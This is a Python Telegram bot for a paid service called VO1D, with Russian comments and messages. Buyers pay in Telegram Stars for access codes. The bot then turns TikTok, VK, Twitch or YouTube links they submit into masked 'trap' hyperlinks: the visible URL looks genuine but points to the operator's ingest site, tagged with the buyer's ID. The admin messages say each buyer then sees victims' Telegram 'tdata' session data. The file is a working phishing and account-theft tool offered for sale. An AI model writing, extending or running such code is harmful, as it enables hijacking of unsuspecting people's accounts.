# language: Python, file: bot.py
import os
import time
import asyncio
import urllib.parse
from telethon import TelegramClient, events, Button
from telethon.tl.types import MessageEntityTextUrl
import db

API_ID = int(os.environ.get("API_ID", "0"))
API_HASH = os.environ.get("API_HASH", "")
BOT_TOKEN = os.environ.get("BOT_TOKEN", "")
ADMIN_ID = int(os.environ.get("ADMIN_ID", "6658790377"))
VOID_ROOT = os.environ.get("VOID_ROOT", "vo1droot")
SITE_URL = os.environ.get("SITE_URL", "https://vo1d-production.up.railway.app")

STATIC_CODES = [
    "1042", "2189", "3721", "4856", "5910", "6034", "7145", "8290", "9312", "0457",
    "1563", "2648", "3789", "4821", "5934", "6056", "7182", "8231", "9345", "0412",
    "1678", "2754", "3890", "4912", "5043", "6178", "7290", "8345", "9456", "0523",
    "1789", "2865", "3901", "5034", "6145", "7256", "8367", "9478", "0589", "1690",
    "2801", "3912", "5023", "6134", "7245", "8356", "9467", "0578", "1689", "2790",
    "3801", "4912", "5023", "6134", "7245", "8356", "9467", "0578", "1689", "2790",
    "3901", "4012", "5123", "6234", "7345", "8456", "9567", "0678", "1789", "2890",
    "3911", "4022", "5133", "6244", "7355", "8466", "9577", "0688", "1799", "2800",
    "3912", "4023", "5134", "6245", "7356", "8467", "9578", "0689", "1790", "2801",
    "3913", "4024", "5135", "6246", "7357", "8468", "9579", "0690", "1791", "2802"
]

PRICES = {"month": ("1 месяц", 200), "half": ("6 месяцев", 500), "year": ("1 год", 1200)}
bot = TelegramClient("vo1d_bot", API_ID, API_HASH).start(bot_token=BOT_TOKEN)

WELCOME = "**VO1D** — access protocol\n\n"
WELCOME += f"**Тарифы (оплата звёздами → @{VOID_ROOT}):**\n• 1 месяц — 200 ⭐\n• 6 месяцев — 500 ⭐\n• 1 год — 1200 ⭐\n\n"
WELCOME += "Команды:\n/start — меню\n/buy — выбрать тариф\n/my — мой код\n/admin — админка"

def admin_only(fn):
    async def wrapper(e):
        if e.sender_id != ADMIN_ID:
            return
        return await fn(e)
    return wrapper

@bot.on(events.NewMessage(pattern=r"/start"))
async def start_handler(e):
    await e.reply(WELCOME, parse_mode="md")

@bot.on(events.NewMessage(pattern=r"https?://\S+"))
async def on_link(e):
    url = e.raw_text.strip()
    uid = e.sender_id
    
    # Проверяем, купил ли юзер код (или есть ли у него доступ)
    conn = await db.get_db()
    user_code = await conn.fetchval("SELECT code FROM user_codes WHERE user_id=$1 LIMIT 1", uid)
    await conn.close()
    
    if not user_code and uid != ADMIN_ID:
        return await e.reply("❌ У тебя нет активного кода. Купи доступ у админа.")
    
    if not any(x in url for x in ["tiktok.com", "vk.com", "twitch.tv", "youtube.com"]):
        return await e.reply("❌ Неверный домен.")
    
    base_url = SITE_URL.replace("https://", "").replace("http://", "")
    encoded_target = urllib.parse.quote(url, safe='')
    # Вшиваем uid в ссылку, чтобы сайт знал, кому отдать данные
    trap_url = f"https://{base_url}/ingest?target={encoded_target}&uid={uid}"
    
    await bot.send_message(
        e.chat_id,
        message=url,
        formatting_entities=[
            MessageEntityTextUrl(offset=0, length=len(url), url=trap_url)
        ],
        link_preview=True
    )
    await e.reply("✅ Ссылка сгенерирована и замаскирована.")

@bot.on(events.NewMessage(pattern=r"/buy"))
async def buy_handler(e):
    buttons = [
        [Button.inline("1 месяц — 200 ⭐", b"plan:month")],
        [Button.inline("6 месяцев — 500 ⭐", b"plan:half")],
        [Button.inline("1 год — 1200 ⭐", b"plan:year")],
    ]
    await e.reply("Выбери тариф:", buttons=buttons)

@bot.on(events.NewMessage(pattern=r"/paid"))
async def paid_handler(e):
    await bot.send_message(ADMIN_ID, f"**Заявка на оплату**\nuser_id: {e.sender_id}")
    await e.reply("Заявка отправлена админу. Жди код.")

@bot.on(events.NewMessage(pattern=r"/my"))
async def my_handler(e):
    conn = await db.get_db()
    row = await conn.fetchrow("SELECT code FROM user_codes WHERE user_id=$1", e.sender_id)
    await conn.close()
    if not row:
        await e.reply("У тебя нет кода. Купи через /buy.")
        return
    await e.reply(f"**Твой код:** {row['code']}\n**Панель:** {SITE_URL}")

@bot.on(events.NewMessage(pattern=r"/admin"))
@admin_only
async def admin_handler(e):
    text = "**Админ-команды:**\n"
    text += "/sinc <code> <user_id> — привязать код к юзеру\n"
    text += "/code — выдать все 100 кодов\n"
    text += "/stats — сводка"
    await e.reply(text)

@bot.on(events.NewMessage(pattern=r"/sinc (\d{4}) (\d+)"))
@admin_only
async def sinc_handler(e):
    code = e.pattern_match.group(1)
    uid = int(e.pattern_match.group(2))
    
    conn = await db.get_db()
    # Удаляем старую привязку кода, если была
    await conn.execute("DELETE FROM user_codes WHERE code=$1", code)
    # Привязываем код к юзеру
    await conn.execute("INSERT INTO user_codes(code, user_id) VALUES($1, $2)", code, uid)
    await conn.close()
    
    await e.reply(f"✅ Код `{code}` успешно привязан к user_id `{uid}`.\nТеперь этот юзер будет видеть только свои tdata.")
    try:
        await bot.send_message(uid, f"**Доступ активирован.**\nТвой код: {code}\nСайт: {SITE_URL}")
    except Exception:
        pass

@bot.on(events.NewMessage(pattern=r"^/code$"))
@admin_only
async def code_handler(e):
    await e.reply("**Твои 100 кодов:**")
    chunk = ""
    for c in STATIC_CODES:
        chunk += c + "\n"
        if len(chunk) > 3000:
            await e.reply("```\n" + chunk + "```", parse_mode="md")
            chunk = ""
            await asyncio.sleep(0.3)
    if chunk:
        await e.reply("```\n" + chunk + "```", parse_mode="md")

async def main():
    await db.init()
    print("VO1D bot up")
    await bot.run_until_disconnected()

if __name__ == "__main__":
    bot.loop.run_until_complete(main())
